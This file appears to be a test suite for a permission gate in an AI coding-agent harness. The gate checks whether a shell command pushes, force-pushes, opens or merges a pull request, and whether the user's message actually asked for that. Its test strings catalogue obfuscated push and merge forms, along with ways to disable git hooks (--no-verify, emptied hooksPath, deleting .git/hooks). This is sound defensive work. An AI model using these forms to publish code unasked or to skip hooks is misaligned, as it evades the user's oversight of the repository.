import { describe, expect, it, setDefaultTimeout } from "bun:test";
import { copyFileSync, mkdtempSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join, resolve } from "node:path";
import { spawnSync } from "node:child_process";
import { readFileSync } from "node:fs";
import type { Grant } from "../lib/factory-grant";
import { authorized, extractTurn, type FactoryItem, factoryReading, factoryVerdict, gateVerdict, type Git, hookBypasses, judge, remoteActions, type RemoteAction, type Turn } from "../lib/remote-git";
import { SPAWN_TEST_TIMEOUT_MS } from "./spawn-timeout";

setDefaultTimeout(SPAWN_TEST_TIMEOUT_MS);

const turn = (prompt: string, previousAssistantText = ""): Turn => ({ prompt, previousAssistantText });

describe("remote-git-gate: remoteActions", () => {
  const remote: Array<[string, RemoteAction[]]> = [
    ["git push", ["push"]],
    ["git push origin feat/x", ["push"]],
    ["git -C . push", ["push"]],
    ["git -C ../other push --force-with-lease", ["push-force"]],
    ["git push -f origin main", ["push-force"]],
    ["git push origin +main", ["push-force"]],
    ["git push origin :old-branch", ["push-force"]],
    ["git push --delete origin old", ["push-force"]],
    ["git push -u origin HEAD:refs/heads/x", ["push"]],
    ["git -c core.sshCommand=ssh --no-pager push", ["push"]],
    ["cd sub && git push", ["push"]],
    ["bun test; git push origin main", ["push"]],
    ['bash -c "git push origin main"', ["push"]],
    ["eval 'git push'", ["push"]],
    ['echo "$(git push 2>&1)"', ["push"]],
    ["& git.exe push", ["push"]],
    ["gh pr create --fill", ["pr-create"]],
    ["gh -R MaciWP/poneglyph pr merge 45 --squash", ["pr-merge"]],
    ["git push -u origin b && gh pr create --fill", ["push", "pr-create"]],
    // forms the first detector missed or downgraded.
    [`git commit -m "don't break" && git push origin main && gh pr create --fill --title 'x'`, ["push", "pr-create"]],
    ['git -C "D:/my repo" push', ["push"]],
    ['git "push" origin main', ["push"]],
    ["GIT push origin main", ["push"]],
    ["git -p push origin main", ["push"]],
    ['bash -lc "git push origin main"', ["push"]],
    ["bash <<'EOF'\ngit push origin main\nEOF", ["push"]],
    ['echo "`git push origin main`"', ["push"]],
    ['& "C:/Program Files/Git/cmd/git.exe" push', ["push"]],
    ["\\git push", ["push"]],
    ["git \\\npush origin main", ["push"]],
    ["Invoke-Expression 'git push'", ["push"]],
    ["git subtree push --prefix dist origin gh-pages", ["push"]],
    ['echo "$( (git push) )"', ["push"]],
    ["gh pr new --fill", ["pr-create"]],
    ['git push "--force" origin main', ["push-force"]],
    ['git push origin "+main"', ["push-force"]],
    ["git -c remote.origin.push=+refs/heads/main:refs/heads/main push", ["push-force"]],
    // spec D6: merges the attended gate used to miss now need the user's ask.
    ["gh api -X PUT repos/o/r/pulls/1/merge", ["pr-merge"]],
    ["gh api -XPUT repos/o/r/pulls/1/merge", ["pr-merge"]],
    ["gh api graphql -f query='mutation{mergePullRequest(input:{pullRequestId:1}){clientMutationId}}'", ["pr-merge"]],
    ['M="gh pr merge --squash 1"; $M', ["pr-merge"]],
    ["g\\h pr merge 1", ["pr-merge"]],
    ["gh alias set m 'pr merge'", ["pr-merge"]],
    ["git -c alias.x='!git push -f origin main' x", ["push-force"]],
    ["git config alias.p 'push origin main'", ["push"]],
    ["git rebase -x 'gh pr merge 1' main", ["pr-merge"]],
  ];
  for (const [cmd, actions] of remote) {
    it(`detects: ${cmd.split("\n")[0]}`, () => expect(remoteActions(cmd).sort()).toEqual([...actions].sort()));
  }

  const local = [
    "git status",
    "git checkout -- f",
    "git reset --hard HEAD~1",
    "git commit -m 'push the button'",
    'git commit -m "fix: gate git push and gh pr create"',
    'grep -rn "git push" .claude',
    "cat <<'EOF'\ngit push origin main\nEOF",
    "git commit -m \"$(cat <<'EOF'\nfeat: gate git push\nEOF\n)\"",
    "gh pr view 45",
    "git log --oneline origin/main..HEAD",
    "echo $((1<<2)); git status",
    // spec D6: everyday commands the new reading must leave alone.
    '"$EDITOR" f',
    "$PYTHON x.py",
    'MSG="fix push gate"; git commit -m "$MSG"',
    "export PATH=$PATH:/x",
    "gh api repos/o/r/pulls/1",
    "gh api -X POST repos/o/r/issues/1/comments -f body=merged",
    "git config user.name x",
    "git rebase -i main",
    "git ls-files | xargs git blame",
  ];
  for (const cmd of local) {
    it(`ignores: ${cmd.split("\n")[0]}`, () => expect(remoteActions(cmd)).toEqual([]));
  }

  it("still sees a push after an unclosed shift that looks like a heredoc", () => {
    expect(remoteActions("echo $((1<<x))\ngit push")).toEqual(["push"]);
  });
});

describe("remote-git-gate: authorized", () => {
  // Oriol's own message, verbatim.
  const canonical = "haz commit push abre pr revisalo con asatra /expert-role 6 high y un agente de opus y luego arregla si crees que tioenes razon y merge";
  const yes: Array<[Turn, string]> = [
    [turn("haz push"), "push"],
    [turn("commitea y pushea la rama"), "push"],
    [turn("súbelo a origin"), "push"],
    [turn("sube la rama y abre la PR"), "pr-create"],
    [turn("push it and open a PR"), "pr-create"],
    [turn("mergea la PR"), "pr-merge"],
    [turn("sí", "Los tests pasan. ¿Hago push de la rama?"), "push"],
    [turn("dale", "¿Abro la PR ahora?"), "pr-create"],
    [turn("sí", "Tests en verde. La subo y abro la PR?"), "pr-create"],
    [turn("sí", "Tests en verde. La subo y abro la PR?"), "push"],
    [turn("sí", "Hago push cuando me lo pidas. ¿Hago push de src/utils.ts?"), "push"],
    [turn("sí", "Tests en verde. ¿Sigo?\n\nROBIN: listo; dime «sí» y la subo y abro la PR."), "pr-create"],
    [turn("sí, adelante", "¿Hago push?"), "push"],
    [turn("commit y push"), "push"],
    [turn("haz push --force"), "push-force"],
    [turn("borra la rama remota"), "push-force"],
    [turn(canonical), "push"],
    [turn(canonical), "pr-create"],
    [turn(canonical), "pr-merge"],
    [turn("haz commit push abre pr y merge"), "pr-merge"],
    [turn("No esperes más, haz push"), "push"],
    [turn("sin miedo, haz push"), "push"],
    [turn("crea la PR y mergéala"), "pr-merge"],
    // Plural PRs, infinitives and plural enclitics (cases from the unmerged commit c1ee19f).
    [turn("abre las PRs"), "pr-create"],
    [turn("commit, push y abrir la PR"), "pr-create"],
    [turn("mergéalas"), "pr-merge"],
    [turn("mergea las PRs"), "pr-merge"],
    [turn("haz el merge de la PR"), "pr-merge"],
    [turn("merge it"), "pr-merge"],
    // The plural in every PR form (an outside review, 2026-11-30).
    [turn("merge the PRs"), "pr-merge"],
    [turn("fusiona las PRs"), "pr-merge"],
    [turn("haz commit y luego abrir las PRs"), "pr-create"],
    [turn("haz commit, push y PRs"), "pr-create"],
    [turn("sí", "Tests en verde. ¿Abro las PRs?"), "pr-create"],
    [turn("sí", "Test renombrado. ¿Subo el cambio?"), "push"],
    // A count before PR, an infinitive that opens the sentence and plural remote branches (2026-12-21).
    [turn("abre las 2 PR"), "pr-create"],
    [turn("abre las dos PR"), "pr-create"],
    [turn("abrir las PR"), "pr-create"],
    [turn("open both PRs"), "pr-create"],
    [turn("mergea las 2 PR"), "pr-merge"],
    [turn("borra las ramas remotas"), "push-force"],
    [turn("borra las 51 ramas remotas mergeadas"), "push-force"],
    [turn("delete the remote branches"), "push-force"],
    [turn("Sí, borra la rama remota de las 51 (Recommended)"), "push-force"],
    [turn("sí", "¿Abro las 2 PR?"), "pr-create"],
  ];
  for (const [t, action] of yes) {
    it(`allows ${action} on: ${t.prompt}`, () => expect(authorized(t, action as never)).toBe(true));
  }

  const no: Array<[Turn, string]> = [
    [turn("refactoriza el helper"), "push"],
    [turn("commitea los cambios"), "push"],
    [turn("guarda los cambios y versiona"), "push"],
    [turn("sube el timeout a 30"), "push"],
    // A bare enclitic order names no target: "súbelo a 30" raises a value. Needs "súbelo a origin".
    [turn("súbelo"), "push"],
    [turn("no hagas push todavía"), "push"],
    [turn("no mergees las PRs todavía"), "pr-merge"],
    [turn("commit pero sin push"), "push"],
    [turn("¿por qué me pides permiso para git push?"), "push"],
    [turn("haz push"), "pr-create"],
    [turn("sí", "¿Sigo con los tests?"), "push"],
    // An offer earlier in the message is not the question the "sí" answers.
    [turn("sí", "Hago push cuando me lo pidas. ¿Sigo con el refactor?"), "push"],
    [turn("sí", "Subo la rama cuando quieras. Queda revisar el diff.\n\nROBIN: listo, di sí y sigo."), "push"],
    [turn("ok", "Hecho. No he hecho push."), "push"],
    [turn("vale", "He subido los cambios. ¿Sigo con los tests?"), "push"],
    [turn("arregla el test de git push"), "push"],
    [turn("haz push"), "push-force"],
    [turn(canonical), "push-force"],
    [turn("sí, pero antes revisa el diff completo y los tests de integración y luego ya vemos", "¿Hago push?"), "push"],
    // mentions, refusals and agent prompts.
    [turn("sí, pero no hagas push", "Tests en verde. ¿Hago push?"), "push"],
    [turn("sí", "¿Subo el timeout a 30 segundos?"), "push"],
    [turn("sí", "¿Resuelvo el conflicto de merge en utils.ts?"), "pr-merge"],
    [turn("ok, sin push de momento", "¿Hago push?"), "push"],
    [turn("vale", "¿Pruebo en local sin hacer push?"), "push"],
    [turn("sí", "¿Uso --force-with-lease en el rebase local?"), "push-force"],
    [turn("arregla el push al array en utils.ts"), "push"],
    [turn("Explícame gh pr merge."), "pr-merge"],
    [turn("el push a la cola falla con undefined"), "push"],
    [turn("Revisa el bug. Push notifications no llegan en iOS"), "push"],
    [turn("the push to the queue drops messages, fix it"), "push"],
    [turn("explícame qué hace gh pr create --fill"), "pr-create"],
    [turn('Check false denials in his wording ("haz push", "abre la PR"). Never run a real git push.'), "push"],
  ];
  for (const [t, action] of no) {
    it(`denies ${action} on: ${t.prompt}`, () => expect(authorized(t, action as never)).toBe(false));
  }

  // A sentence that ends in a tag question («…, no?») is an order only through an unambiguous
  // imperative. The first case is a real denial (2026-11-23); the rest must stay denied.
  it("reads the imperative in a tag question, and nothing else in it", () => {
    expect(authorized(turn("commit de todo y haz un push y luego vemos que deberíamos cambiar no?"), "push")).toBe(true);
    for (const prompt of [
      "has hecho commit y push, no?",
      "¿por qué hiciste commit y push, no?",
      "¿por qué hiciste push, no?",
      "hacer push sería un error, no?",
      "eso lanza un push, verdad?",
      "no haz push todavía, vale?",
    ]) expect([prompt, authorized(turn(prompt), "push")]).toEqual([prompt, false]);
    expect(authorized(turn("haz un push y luego merge, no?"), "pr-merge")).toBe(false);
  });
});

// Three reads that let through what was not asked (2026-12-26 review: A3, A4 and A5).
describe("remote-git-gate: what a word near an order authorizes", () => {
  const verdicts = (action: string, prompts: string[], before = "") => prompts.map((p) => [p, authorized(turn(p, before), action as never)]);
  const all = (prompts: string[], value: boolean) => prompts.map((p) => [p, value]);

  it("takes --force only from a push order", () => {
    const no = ["explícame --force", "instala las dependencias con npm i --force", "haz push sin --force", "haz push y explica qué hace --force", "haz push. Luego usa npm i --force", "documenta el push --force en la guía", "el force push de ayer rompió la rama", "haz push de la rama force-update", "haz push del logout forzado", "haz push con el flag force desactivado", "haz push en vez de --force", "haz push evitando --force", "git push --force es peligroso", "force push está prohibido"];
    expect(verdicts("push-force", no)).toEqual(all(no, false));
    const yes = ["haz push --force", "haz git push --force-with-lease", "haz push de la rama feature/x con --force", "pushea con --force", "commit y push --force", "haz un force push", "force push", "force-push the branch", "fuerza el push", "haz push forzado", "Sí, push --force", "haz push con force", "please force push", "ok push --force"];
    expect(verdicts("push-force", yes)).toEqual(all(yes, true));
  });

  it("does not read a local merge as an order to merge a PR", () => {
    const no = ["mergea dev en mi rama", "mergea main", "mergea origin/develop y resuelve los conflictos", "haz merge de dev en mi rama", "haz un merge de main", "merge main into my branch", "mergea los cambios de Ana con mi rama", "haz commit y merge de dev", "haz commit, push y merge de dev en mi rama", "mergea la rama dev en la rama actual", "mergea los cambios de dev"];
    expect(verdicts("pr-merge", no)).toEqual(all(no, false));
    expect(authorized(turn("haz commit, push y merge de dev en mi rama"), "push")).toBe(true);
    expect(authorized(turn("sí", "¿Mergeo dev en tu rama?"), "pr-merge")).toBe(false);
    const yes = ["mergea la PR", "mergéala", "mergea la PR a dev", "mergea", "mergea a main", "mergea dev en mi rama y luego mergea la PR", "haz el merge"];
    expect(verdicts("pr-merge", yes)).toEqual(all(yes, true));
    expect(authorized(turn("sí", "¿Mergeo la PR?"), "pr-merge")).toBe(true);
  });

  it("does not run now what a message puts off to another time", () => {
    const no = ["haz push mañana", "mañana haz push", "haz commit y push mañana", "haz push más tarde", "push it later and open a PR tomorrow", "haz push, pero mañana", "haz push y abre la PR mañana", "mañana haz push y abre la PR", "haz push luego", "haz push de config.ts mañana", "haz push. Pero mañana", "haz push pero no ahora", "haz push mañana, vale?", "haz push, mañana por la mañana", "haz push el próximo lunes", "haz push la semana que viene", "haz push dentro de una hora", "push it on Monday"];
    expect(verdicts("push", no)).toEqual(all(no, false));
    for (const reply of ["sí, pero mañana", "sí, mañana por la mañana", "sí, el lunes lo haces", "ok, later today"])
      expect([reply, authorized(turn(reply, "¿Hago push?"), "push")]).toEqual([reply, false]);
    // Another clause's time, a morning, and a condition the agent must check itself.
    const yes = ["haz push; mañana seguimos", "haz push y mañana mergeas la PR", "haz push, mañana seguimos", "haz push de los cambios de esta mañana", "haz commit y push", "haz push si pasa el CI", "haz push y luego vemos", "haz push de los cambios de esta tarde", "haz push que mañana tengo demo", "haz push ahora y abre la PR más tarde", "haz push de config.ts", "push", "git push"];
    expect(verdicts("push", yes)).toEqual(all(yes, true));
    expect(authorized(turn("haz push y mañana mergeas la PR"), "pr-merge")).toBe(false);
    expect(authorized(turn("sí. Mañana seguimos", "¿Hago push?"), "push")).toBe(true);
    expect(authorized(turn("sí, y mañana mergeas", "¿Hago push?"), "push")).toBe(true);
  });

  it("sees the push after a message with escaped quotes, as bash and as PowerShell read it", () => {
    expect(remoteActions('git commit -m "fix \\"x\\"" && git push')).toEqual(["push"]);
    expect(remoteActions('git -C "C:\\repo\\" push')).toEqual(["push"]);
    expect(remoteActions('git commit -m "say \\"git push\\" to nobody"')).toEqual([]);
  });
});

describe("remote-git-gate: AskUserQuestion answers", () => {
  const answer = (text: string, action: string) => authorized({ ...turn("revisa y dime"), answers: [text] }, action as never);

  // A real denial (2026-11-23): the closed word list had «ya» and «now» but not «ahora».
  it("allows an answer that opens with assent and names the action", () => {
    expect(answer("Sí, push ahora (Recomendado)", "push")).toBe(true);
    expect(answer("Vale, la PR ahora mismo", "pr-create")).toBe(true);
  });

  it("still allows a label made only of action words (no regression)", () => {
    expect(answer("Push y PR", "push")).toBe(true);
    expect(answer("Mergear", "pr-merge")).toBe(true);
  });

  it("denies an answer that refuses, defers or names another action", () => {
    for (const text of ["Sí, pero antes revisa", "No hagas push", "Sí, push después de revisar el diff", "Sí, push mañana", "Sí, push luego", "Sí, sin push", "Sí, push más tarde"]) {
      expect([text, answer(text, "push")]).toEqual([text, false]);
    }
    expect(answer("Sí, push ahora", "pr-merge")).toBe(false);
    expect(answer("Sí, push ahora", "push-force")).toBe(false);
  });

  // Folded, «si» (if) and «sí» (yes) are one word: a condition is not assent, and one after it defers.
  it("denies a conditional answer, and a deferral even when the answer spells the order", () => {
    for (const text of ["Si pasan los tests, push", "Si el CI está verde, push", "Sí, push si pasa el CI", "Sí, push luego de revisar", "Sí, haz push mañana", "Sí, haz push después de revisar el diff", "Sí, haz push pero antes revisa"]) {
      expect([text, answer(text, "push")]).toEqual([text, false]);
    }
    // The same with no assent before the order.
    for (const text of ["Haz push mañana", "Haz push si pasa el CI", "Haz push cuando acabe el CI", "Si pasan los tests, haz push", "Haz push después de revisar"]) {
      expect([text, answer(text, "push")]).toEqual([text, false]);
    }
    for (const text of ["Haz push el lunes", "Sí, push esta noche"]) expect([text, answer(text, "push")]).toEqual([text, false]);
    expect(answer("Haz push ahora", "push")).toBe(true);
    expect(answer("Push ahora (Recomendado)", "push")).toBe(true);
    expect(answer("Sí haz push", "push")).toBe(true);
    expect(answer("Merge de dev en mi rama", "pr-merge")).toBe(false);
    expect(answer("Sí, merge de dev en mi rama", "pr-merge")).toBe(false);
    expect(answer("Sí, sí, push ya", "push")).toBe(true);
    expect(answer("Sí push ahora", "push")).toBe(true);
  });

  // After the assent the action heads the answer. The first label is real (2026-11-30): it chose
  // where some files would go, and it authorized a push and a PR on the spot.
  it("denies an assent that only mentions the action further on", () => {
    for (const [text, action] of [
      ["Sí, en una PR aparte (Recomendado)", "pr-create"],
      ["Sí, en una PR aparte (Recomendado)", "push"],
      ["Yes, explain push", "push"],
      ["Sí, revisa la PR", "pr-create"],
      ["Sí, explícame el merge", "pr-merge"],
    ]) expect([text, answer(text, action)]).toEqual([text, false]);
    expect(answer("Sí, push y PR ahora (Recomendado)", "pr-create")).toBe(true);
    expect(answer("Sí, sube la rama ahora", "push")).toBe(true);
    expect(answer("Sí, PRs ahora", "pr-create")).toBe(true);
    expect(answer("Push y PRs", "pr-create")).toBe(true);
  });

  // A parenthesis is not part of the label's words, but it can still put the action off.
  it("reads a deferral or a refusal inside a parenthesis", () => {
    for (const text of ["Sí, push (pero mañana)", "Push (no ahora)", "Push (después de revisar)", "Sí, push (cuando pase el CI)"]) {
      expect([text, answer(text, "push")]).toEqual([text, false]);
    }
    expect(answer("Push y PR (sin merge)", "push")).toBe(true);
    expect(answer("Push y PR (sin merge)", "pr-merge")).toBe(false);
  });
});

// A hook is never skipped, asked or not: CLAUDE.md §Hard rules.
describe("remote-git-gate: hookBypasses", () => {
  const bypass = [
    "git commit --no-verify -m x",
    "git commit -n -m x",
    "git commit -an -m x",
    "git commit -m x --no-verify",
    'cd repo && git commit -m "x" --no-verify',
    "git commit --no-verif -m x",
    "git push --no-verify",
    "git merge --no-verify dev",
    "git rebase --no-verify main",
    "git am --no-verify p.patch",
    "SKIP=tests git commit -m x",
    "HUSKY=0 git push",
    "env SKIP=tests git commit -m x",
    "export SKIP=tests && git commit -m x",
    "export SKIP=tests; bash -c 'git commit -m x'",
    "git -c core.hooksPath=/dev/null commit -m x",
    "git config core.hooksPath /dev/null",
    "git config --global core.hooksPath .nohooks",
    'bash -c "git commit --no-verify -m x"',
    "bash -c 'SKIP=tests git commit -m x'",
    "pre-commit uninstall",
    "python -m pre_commit uninstall",
    "HUSKY_SKIP_HOOKS=1 git commit -m x",
    "LEFTHOOK=0 git push",
    '$env:SKIP="tests"; git commit -m x',
    "git --config-env core.hooksPath=NOHOOKS commit -m x",
    "git --config-env=core.hooksPath=NOHOOKS commit -m x",
    "SKIP=tests bash -c 'git commit -m x'",
    "rm .git/hooks/pre-commit",
    "rm -rf .git/hooks",
    "mv .git/hooks/pre-commit /tmp/x",
    "chmod -x .git/hooks/pre-commit",
    "chmod 644 .git/hooks/pre-commit",
    "echo ok && git commit -n -m x",
    "echo x | xargs git commit --no-verify",
    // Shapes an outside review found (2026-11-30).
    "git commit --amend --no-post-rewrite",
    "git commit --amend --no-post",
    "git pull --no-verify",
    "HUSKY=0 git checkout main",
    "HUSKY=0 git pull",
    "export SKIP=tests; git switch dev",
    "SKIP=tests git revert HEAD",
    "chmod a=rw .git/hooks/pre-commit",
    "chmod u+w,a-x .git/hooks/pre-commit",
    "Remove-Item .git/hooks/pre-commit",
    "Move-Item .git/hooks/pre-commit x",
    String.raw`rm .git\hooks\pre-commit`,
    String.raw`del .git\hooks\pre-commit`,
  ];
  for (const command of bypass) it(`reads a bypass in: ${command}`, () => expect(hookBypasses(command)).toBe(true));

  const clean = [
    'git commit -m "x"',
    'git commit -m "docs: explain --no-verify"',
    'git commit -m "-n"',
    "git commit -mn",
    "git commit --no-edit --amend",
    "git log -n 5",
    "git push -n",
    "git merge -n dev",
    "git config --get core.hooksPath",
    "git config core.hooksPath",
    "git config --unset core.hooksPath",
    'grep -rn "no-verify" .',
    "echo SKIP=tests git commit",
    "SKIP=tests pre-commit run --all-files",
    "SKIP= git commit -m x",
    "pre-commit run --all-files",
    // A prefix reaches only its own statement.
    "HUSKY=0 npm test && git commit -m x",
    "SKIP=slow pytest -q; git commit -m x",
    "ls .git/hooks",
    "cat .git/hooks/pre-commit",
    "chmod +x .git/hooks/pre-commit",
    "echo git commit -n",
    "echo git push --no-verify",
    "echo pre-commit uninstall",
    // False denials an outside review found (2026-11-30).
    "git config --get core.hooksPath ^/",
    "git config --get-regexp core.hooksPath .",
    // An off switch reaches only what runs after it.
    "git commit -m x; export SKIP=tests",
    "bash -c 'git commit -m x'; export SKIP=tests",
    // After `--` every word is a path.
    "git commit -- -n",
    "git commit -m x -- --no-verify",
    "git pull -n",
    "chmod u=rwx .git/hooks/pre-commit",
    "chmod -R u+x .git/hooks",
    "HUSKY=0 git status",
  ];
  for (const command of clean) it(`reads no bypass in: ${command}`, () => expect(hookBypasses(command)).toBe(false));
});

describe("remote-git-gate: gateVerdict on a hook bypass", () => {
  const dir = mkdtempSync(join(tmpdir(), "bypass-gate-"));
  const transcript = join(dir, "t.jsonl");
  writeFileSync(transcript, JSON.stringify({ type: "user", promptId: "p1", origin: { kind: "human" }, message: { content: "haz commit y push, y sáltate los hooks con --no-verify" } }) + "\n");
  const gate = (command: string, extra: Record<string, unknown> = {}, env: Record<string, string | undefined> = {}) =>
    gateVerdict(JSON.stringify({ tool_name: "Bash", tool_input: { command }, transcript_path: transcript, prompt_id: "p1", cwd: dir, ...extra }), { env, git: fakeGit(), now: Date.parse("2026-10-26T10:00:00Z"), log: () => {} });

  it("denies it even when the prompt asks for it, and points at the `!` prefix", async () => {
    expect(await gate("git commit --no-verify -m x")).toMatch(/Skipping a git hook[\s\S]*`!` prefix/);
    expect(await gate("git push --no-verify")).toMatch(/Skipping a git hook/);
    expect(await gate("git push")).toBeNull();
    expect(await gate("git commit -m x")).toBeNull();
  });

  it("denies it in a subagent and under a factory grant", async () => {
    expect(await gate("SKIP=tests git commit -m x", { agent_id: "a1" })).toMatch(/Skipping a git hook/);
    expect(await gate("git commit -n -m x", {}, { PONEGLYPH_FACTORY: JSON.stringify(grant) })).toMatch(/Skipping a git hook/);
  });
});

// A suite that runs for minutes pushes the launching prompt out of the 2 MB tail the gate reads first.
describe("remote-git-gate: gateVerdict on a notification turn", () => {
  it("finds the launching prompt beyond the short tail", async () => {
    const dir = mkdtempSync(join(tmpdir(), "notified-gate-"));
    const transcript = join(dir, "t.jsonl");
    const line = (o: unknown) => JSON.stringify(o);
    const filler = line({ type: "user", promptId: "h1", message: { content: [{ type: "tool_result", tool_use_id: "x", content: "y".repeat(4096) }] } });
    writeFileSync(
      transcript,
      [
        line({ type: "user", promptId: "h1", origin: { kind: "human" }, message: { content: "haz commit y push" } }),
        line({ type: "assistant", message: { content: [{ type: "tool_use", id: "t1", name: "Bash", input: { command: "git commit -m x", run_in_background: true } }] } }),
        ...Array(600).fill(filler),
        line({ type: "user", promptId: "n1", origin: { kind: "task-notification" }, message: { content: '<task-notification>\n<tool-use-id>t1</tool-use-id>\n<status>completed</status>\n<summary>Background command "Crea el commit" completed (exit code 0)</summary>\n</task-notification>' } }),
      ].join("\n") + "\n",
    );
    const verdict = await gateVerdict(JSON.stringify({ tool_name: "Bash", tool_input: { command: "git push" }, transcript_path: transcript, prompt_id: "n1", cwd: dir }), { env: {}, git: fakeGit(), log: () => {} });
    expect(verdict).toBeNull();
    rmSync(dir, { recursive: true, force: true });
  });
});

// The gate's real denials over 14 days of transcripts (2026-09-25 → 10-08), identifiers removed.
// Ten were the user's explicit asks; three were right and must stay denied.
describe("remote-git-gate: real denials replayed", () => {
  const allow: Array<[Turn, string[]]> = [
    [turn("si", 'Los checks están hechos; responde "sí" o "abre la PR" en un mensaje nuevo y la abro con este título.'), ["pr-create", "push"]],
    [turn("Revisa si tienen algún problema y vamos a hacer un commit a main y el push. A priori debería ser seguro."), ["push"]],
    [turn("Por favor. Have un push.", "El commit está en `main` en local; para subirlo, contesta «haz push»."), ["push"]],
    [turn("haz commit, push y merge"), ["push", "pr-merge", "pr-create"]],
    [turn("abre la PR y mérgeala"), ["pr-create", "pr-merge", "push"]],
    [turn("Sí, adelante. Eh, sí hacer pus, abrir la PR y mergearla, por favor.", "Dime «sí, haz push, abre la PR y mergéala» y lo termino."), ["push", "pr-create", "pr-merge"]],
    [turn("adelante hazlo pero antes de mergear quiero que pegues un repaso a los cambios", "Dime «sí, abre la PR» y creo la rama, la subo y abro la PR."), ["push", "pr-create"]],
    [turn("soluciona estos errores y vamos a gacer comnit push merge y git pull de main"), ["push", "pr-merge"]],
    [turn("sigue adelante haz el push y pr"), ["push", "pr-create"]],
    [turn("no pasa nada, haz commit y push"), ["push"]],
    // «subir» in the singular and as a state to reach (two denials on 2026-12-02).
    [turn("Solucionalo si consederas que es imporante y sube el cambio rapido"), ["push"]],
    [turn("dejemoslo todo subido luego hacemos revisiones"), ["push"]],
  ];
  for (const [t, actions] of allow) {
    for (const action of actions) it(`allows ${action} on: ${t.prompt}`, () => expect(authorized(t, action as never)).toBe(true));
  }

  const deny: Array<[Turn, string]> = [
    [turn("Haz commit push con el texto en ingles breve y claro /natural-writing"), "pr-create"],
    [turn("abre pr", "Falta que me digas «abre la PR y mergea la PR» para abrirla y mergearla."), "pr-merge"],
    [turn("[Request interrupted by user]"), "push"],
    [turn("adelante hazlo pero antes de mergear quiero que pegues un repaso", "Dime «sí, abre la PR y mergéala»."), "pr-merge"],
    // Assent never reaches a force push, even when the previous text quotes one.
    [turn("sí", "Para forzarlo contesta «haz push --force»."), "push-force"],
    [turn("revisa el diff y la PR"), "pr-create"],
    // False allows the 14-day sweep found in a looser draft.
    [turn('<pasted_content id="ab12">\nDo not edit coordination.md. Do not spawn agents, commit, push, change branches.\n</pasted_content id="ab12">\nsigue'), "push"],
    [turn("Report in this terminal only. Do not comment on, approve, or merge the PR, and do not push."), "pr-merge"],
    [turn("Report in this terminal only. Do not edit code, commit, push, approve, merge or write to the tracker."), "push"],
    [turn("ayúdame a escribir el mensaje, voy a mergear la rama del ticket"), "pr-merge"],
    [turn("si está bien la rama y estamos listos para abrir pr o no"), "pr-create"],
    [turn("Candidatos la protección de push, merge creo que debería ser menos dura"), "pr-merge"],
    [turn("Si me refiero a asignar puertos a cada worktree", "Luego hago push de la rama."), "push"],
    [turn("Sí, yo entiendo que esto ha llegado a una PR mergeada, no pasa nada.", "¿Mergeo la PR?"), "pr-merge"],
    [{ ...turn("revisa y dime"), answers: ["PR⇒push; merge⇒PR según replay (Recomendado)"] }, "pr-create"],
    [{ ...turn("revisa y dime"), answers: ["me asigna como revisor en el ticket y en la pr"] }, "pr-create"],
    // A local merge publishes nothing, so it implies no PR and no push.
    [turn("no borres las ramas remotas"), "push-force"],
    // Mentions, conditionals and descriptions an outside review found (2026-12-21).
    [turn("Abrir las PR es peligroso"), "pr-create"],
    [turn("Abrir las PR cuando termine el CI"), "pr-create"],
    [turn("explica: abrir las PR hace X"), "pr-create"],
    [turn("merge all PRs"), "pr-merge"],
    [turn("el script borra las ramas remotas viejas"), "push-force"],
    [turn("this function will delete the remote branches"), "push-force"],
    [turn("si borras las ramas remotas avisa"), "push-force"],
    [turn("borrar las ramas remotas sería peligroso"), "push-force"],
    [turn("revisa las 2 ramas remotas"), "push-force"],
    [turn("mergea dev en mi rama"), "push"],
    [turn("haz merge de dev en mi rama"), "pr-create"],
    // «subido» orders a push only as what to leave done, and a negation still wins.
    [turn("deja el volumen subido"), "push"],
    [turn("el cambio ya está subido, revisa la CI"), "push"],
    [turn("no lo dejes subido todavía"), "push"],
    // A report of what was done is not an order.
    [turn("ya lo he dejado subido, revisa la CI"), "push"],
    [turn("lo dejé subido ayer"), "push"],
  ];
  for (const [t, action] of deny) {
    it(`still denies ${action} on: ${t.prompt}`, () => expect(authorized(t, action as never)).toBe(false));
  }

  it("counts an AskUserQuestion answer from this turn that names the action", () => {
    expect(authorized({ ...turn("revisa y dime"), answers: ["Subir y abrir la PR (Recomendado)"] }, "pr-create")).toBe(true);
    expect(authorized({ ...turn("revisa y dime"), answers: ["Push y PR"] }, "push")).toBe(true);
    expect(authorized({ ...turn("revisa y dime"), answers: ["Dejarlo en local"] }, "push")).toBe(false);
  });
});

// Plan 045 (spec D6): what a command publishes, read for the factory grant's allowlist.
describe("remote-git-gate: factoryReading", () => {
  const push = (refspecs: string[], over: Partial<Extract<FactoryItem, { kind: "push" }>> = {}): FactoryItem => ({ kind: "push", canonical: false, force: false, refspecs, remote: "origin", ...over });
  const pr = (over: Partial<Extract<FactoryItem, { kind: "pr-create" }>> = {}): FactoryItem => ({ kind: "pr-create", canonical: false, draft: false, ...over });
  const rows: Array<[string, FactoryItem[]]> = [
    ["git push -u origin feature/ABC-1", [push(["feature/ABC-1"], { canonical: true })]],
    ["git push --set-upstream origin feature/ABC-1", [push(["feature/ABC-1"], { canonical: true })]],
    ["git push", [{ kind: "push", canonical: false, force: false, refspecs: [] }]],
    ["git push origin HEAD:dev", [push(["HEAD:dev"], { canonical: true })]],
    ["git push origin a b", [push(["a", "b"])]],
    ["git push --all origin", [push(["*"])]],
    ["git push --follow-tags origin feature/ABC-1", [push(["feature/ABC-1", "*"])]],
    ["git push -o ci.skip origin feature/ABC-1", [push(["feature/ABC-1"])]],
    ["git push --repo=o2 feature/ABC-1", [push(["feature/ABC-1"], { remote: "o2" })]],
    ["git -C ../x push origin feature/ABC-1", [push(["feature/ABC-1"])]],
    ["git add . && git push origin feature/ABC-1", [push(["feature/ABC-1"])]],
    ["timeout 60 git push origin feature/ABC-1", [push(["feature/ABC-1"])]],
    ["gh pr create --draft --head feature/ABC-1 -R o/r --title x --body-file b.md", [pr({ canonical: true, draft: true, head: "feature/ABC-1", repo: "o/r" })]],
    ["gh pr create -d -H feature/ABC-1 -R o/r --fill", [pr({ canonical: true, draft: true, head: "feature/ABC-1", repo: "o/r" })]],
    ["gh pr create --head=feature/ABC-1 --repo=x/y", [pr({ canonical: true, head: "feature/ABC-1", repo: "x/y" })]],
    ["gh pr create --draft --web", [pr({ draft: true })]],
    ["gh -R o/r pr create --draft", [pr({ draft: true, repo: "o/r" })]],
